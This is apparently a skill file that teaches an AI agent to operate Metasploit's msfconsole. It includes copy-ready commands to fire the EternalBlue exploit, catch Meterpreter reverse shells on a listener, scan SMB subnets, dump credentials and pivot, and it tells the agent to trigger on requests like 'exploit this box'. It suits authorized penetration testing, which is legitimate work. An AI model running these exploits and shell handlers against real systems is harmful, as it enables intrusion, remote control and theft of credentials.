---
name: msfconsole
description: Use this skill whenever a task involves exploiting a known vulnerability, running a Metasploit module, launching a payload handler/listener, post-exploitation on an existing session, Meterpreter, auxiliary scanning (SMB/SSH/HTTP login brute, version checks), searching for an exploit by CVE or service, multi/handler to catch a reverse shell, pivoting, or any use of Metasploit / msfconsole. Trigger on phrases like "exploit this box", "use Metasploit", "find an exploit for", "start a handler", "catch the reverse shell", "run the EternalBlue module", "search for a CVE module", "get a meterpreter session", "run a post module", or any mention of msfconsole / metasploit / msf directly — even if the user doesn't name it but the task is exploitation, payload delivery, or post-exploitation via Metasploit.
---

# msfconsole (Metasploit Framework)

## What It Is

msfconsole is the interactive console for the Metasploit Framework — the standard platform for exploit selection and delivery, payload generation, handler/listener management, auxiliary scanning, and post-exploitation (including Meterpreter).

**Check installed:** `msfconsole --version`
**No root required to run**, but raw-socket auxiliary modules, low-port listeners (`LPORT` < 1024), and some exploits need root/sudo. The PostgreSQL backend (for `db_*`, workspaces, loot) needs initializing once: `msfdb init`.

---

## How It Works

1. **Search** — `search` finds a module by name, CVE, service, or platform.
2. **Select** — `use <module>` loads it; the prompt changes to show the active module.
3. **Configure** — `show options` lists required settings; `set <OPT> <val>` assigns `RHOSTS` (target), `LHOST`/`LPORT` (your listener), `PAYLOAD`, etc.
4. **Check (optional)** — `check` tests whether the target is vulnerable without firing the exploit.
5. **Run** — `run` (or `exploit`) executes. On success an exploit opens a session.
6. **Post-exploit** — interact with the session (`sessions -i`), run `post/` modules, pivot, dump creds, etc.

**Default behavior:** with no arguments msfconsole launches interactively and waits at `msf6 >`. For automation, drive it non-interactively with `-x` (inline commands) or `-r` (resource script) and finish with `exit`.

---

## Agent Integration — Hannibal

- **Invoke (non-interactive — preferred):** `msfconsole -q -x 'use <module>; set RHOSTS <t>; set LHOST <ip>; run; exit'` (semicolon-separated), or `msfconsole -q -r script.rc` to run a resource file. Always end with `exit` so the process returns. `-q` suppresses the banner.
- **Privileges:** none for most modules; sudo for low `LPORT`, raw-socket auxiliaries, and some local exploits.
- **Timeouts:** startup ~10–30s (module load); a single exploit attempt seconds to a couple minutes; brute-force auxiliaries can run long — bound them and/or set module timeout options. A `multi/handler` listener waits indefinitely for a callback — run it in the background.
- **Exit codes:** the process exit code is not a reliable success signal — parse stdout. Success markers: `Meterpreter session N opened`, `Command shell session N opened`, `[+]` lines. Failure: `Exploit completed, but no session was created`, `[-]` errors.
- **Nothing-found vs failure:** "Exploit completed, but no session was created" means the target was not exploitable (patched / wrong target / bad options) — a legitimate negative, not a tool error. A Ruby stack trace or "Invalid module" is a tool/config failure.
- **Cleanup:** sessions persist on the target until closed — `sessions -K` kills all; remove any uploaded payloads/artifacts. A backgrounded handler keeps a port bound — kill the process when done.
- **Chain output to:** import recon first with `db_nmap`/`db_import`; pair with **msfvenom** to generate the payload that `multi/handler` catches; feed creds to hashcat/john; pivot to further nmap/auxiliary scans through the session (`route`/`autoroute`).

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Find a module by service/CVE | `search <term>` (e.g. `search cve:2017-0144`) |
| Load a module | `use <module-path>` |
| See required settings | `show options` |
| Set target | `set RHOSTS <ip/range>` |
| Set listener for reverse payload | `set LHOST <ip>; set LPORT <port>` |
| Test vulnerability without exploiting | `check` |
| Fire the exploit | `run` or `exploit` |
| Just catch a reverse shell | `use exploit/multi/handler` + matching `PAYLOAD`/`LHOST`/`LPORT` |
| Run module in background | `exploit -j` (as a job) |
| List sessions | `sessions -l` |
| Interact with a session | `sessions -i <id>` |
| Run a post module | `use post/<...>; set SESSION <id>; run` |
| Import nmap results | `db_nmap <nmap args>` or `db_import <file>` |
| Automate end-to-end | `msfconsole -q -x '...; exit'` or `-r script.rc` |

---

## Startup Options (CLI)

| Flag | Description |
|------|-------------|
| `-q` | Quiet — suppress the banner (use for scripted runs) |
| `-x '<cmds>'` | Run semicolon-separated console commands on startup |
| `-r <file>` | Execute a resource (`.rc`) script on startup |
| `-o <file>` | Output/log to a file |
| `-n` | Disable database support |
| `-v` / `--version` | Print framework version |
| `-h` | Help |

## Key Console Commands

| Command | Purpose |
|---------|---------|
| `search <term>` | Find modules. Filters: `type:`, `platform:`, `cve:`, `name:`, `rank:` |
| `use <module>` | Select a module by path or search index |
| `info` | Show module details, options, targets, references |
| `show options` / `show targets` / `show payloads` | Inspect required settings, target list, compatible payloads |
| `set <OPT> <val>` / `setg <OPT> <val>` | Set an option (`setg` = global, persists across modules) |
| `unset <OPT>` | Clear an option |
| `check` | Test vulnerability without exploiting (where supported) |
| `run` / `exploit` | Execute the module |
| `exploit -j` | Run as a background job |
| `sessions -l` | List active sessions |
| `sessions -i <id>` | Interact with a session |
| `sessions -K` | Kill all sessions |
| `background` (or Ctrl-Z) | Background the current session |
| `jobs` / `kill <id>` | List / kill background jobs (e.g. handlers) |
| `db_nmap <args>` | Run nmap and store results in the MSF DB |
| `db_import <file>` | Import an nmap XML / scan into the workspace |
| `workspace` | Manage DB workspaces |

## Module Categories

| Path prefix | What it contains |
|-------------|------------------|
| `exploit/` | Active exploits (open a session on success) |
| `auxiliary/` | Scanners, fuzzers, login brute-force, DoS — no payload/session |
| `payload/` | Shellcode delivered by exploits (reverse/bind, staged/stageless) |
| `post/` | Post-exploitation — needs an active `SESSION` |
| `encoder/` | Encode payloads (mostly used via msfvenom) |
| `nop/` | NOP generators |
| `evasion/` | AV-evasion module type |

---

## Common Commands

```bash
# Launch interactive console (quiet)
msfconsole -q

# Catch a reverse shell with multi/handler (match msfvenom payload exactly)
msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD windows/meterpreter/reverse_tcp; \
  set LHOST 10.0.0.1; set LPORT 4444; exploit -j'

# Run an exploit fully non-interactively
msfconsole -q -x 'use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS 10.0.0.5; \
  set LHOST 10.0.0.1; set LPORT 4444; run; exit'

# Drive from a resource script
msfconsole -q -r handler.rc

# Auxiliary: SMB version scan across a subnet
msfconsole -q -x 'use auxiliary/scanner/smb/smb_version; set RHOSTS 10.0.0.0/24; run; exit'

# Search for a module by CVE
msfconsole -q -x 'search cve:2017-0144; exit'

# Run nmap and store results in the database, then list hosts
msfconsole -q -x 'db_nmap -sV 10.0.0.0/24; hosts; services; exit'
```

Example `handler.rc` resource script:
```
use exploit/multi/handler
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST 10.0.0.1
set LPORT 4444
exploit -j
```

---

## Caveats

- **Authorization is mandatory.** Only exploit systems you own or are explicitly authorized to test. Exploits can crash services and cause downtime.
- **`search` filters help a lot:** `search type:exploit platform:windows name:smb` narrows hundreds of results fast.
- **Payload must match.** A `multi/handler` only catches the exact `PAYLOAD`/`LHOST`/`LPORT` it is set for — keep it identical to what msfvenom generated (incl. staged vs stageless, arch, OS).
- **Database is optional but valuable.** Run `msfdb init` once to enable `db_nmap`, `hosts`, `services`, `loot`, and workspaces. Without it, those commands warn that no DB is connected.
- **`post/` modules need a session.** Set `SESSION <id>` first; they fail with no active session.
- **Some exploits are one-shot.** Memory-corruption exploits may crash the service on failure — `check` first when available, and avoid `-T5`-style retries against fragile targets.
- **Noisy.** Default payloads and module traffic are signatured by IDS/EDR; expect detection on monitored networks.
